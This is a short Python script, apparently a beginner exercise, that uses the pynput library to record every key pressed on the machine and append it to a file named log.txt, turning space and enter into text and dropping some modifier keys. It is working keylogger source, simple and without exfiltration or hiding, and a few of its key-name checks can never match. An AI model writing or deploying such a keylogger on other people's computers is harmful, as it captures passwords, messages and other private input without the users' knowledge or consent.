#storing the keystrokes in a text file
# r-reading, w-writing , a-appending
from pynput.keyboard import Listener

def write_to_file(key):
    letter=str(key)
    letter=letter.replace("'","") 

    if letter == "Key.space":
        letter = ' '
    if letter == "Key.shift_r":
        letter= ''
    if letter== "Key.ctrl_l":
        letter=''
    if letter== "Key.enter":
        letter='\n'
    if letter =="Key.caps_lock":
        letter = ''
    if letter =="Key.backspaceKey":
        letter =''
    if letter =="Key.shiftKey.left":
        letter =''
   
    with open("log.txt",'a') as f:
        f.write(letter)

with Listener(on_press=write_to_file) as l:
    l.join()#add single quotes to every letter typed and joins the word together